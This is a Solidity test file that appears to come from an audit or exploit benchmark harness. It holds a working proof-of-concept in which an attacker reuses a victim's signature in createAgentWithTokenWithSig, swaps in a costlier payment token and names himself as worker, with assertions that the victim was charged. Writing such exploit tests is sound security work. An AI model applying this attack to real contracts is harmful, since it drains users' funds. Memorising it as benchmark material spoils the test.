// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L05_r1 is ExhibitHarness {
    MockERC20 internal expensiveToken;
    address internal victim;
    address internal attacker;

    uint256 internal constant CHEAP_COST = 100e18;
    uint256 internal constant EXPENSIVE_COST = 1000e18;

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER_URL = "https://server";

    function exploit() internal override {
        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        expensiveToken = new MockERC20();
        _measureToken(address(expensiveToken));

        _configurePayments();
        _fundAndApprove();
        _performAttack();
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CHEAP_COST);

        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(expensiveToken), EXPENSIVE_COST);
    }

    function _fundAndApprove() private {
        mockToken.mint(victim, CHEAP_COST);
        expensiveToken.mint(victim, EXPENSIVE_COST);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _performAttack() private {
        bytes32 pid = keccak256(bytes("fresh-project"));
        (bytes memory sig, ) = generateSignature(pid, PROPOSAL, SERVER_URL);

        uint256 beforeBal = expensiveToken.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid,
            PROPOSAL,
            attacker,
            SERVER_URL,
            address(expensiveToken),
            sig
        );

        assertEq(
            expensiveToken.balanceOf(victim),
            beforeBal - EXPENSIVE_COST,
            "victim did not pay substituted token"
        );

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "worker not substituted");
    }
}
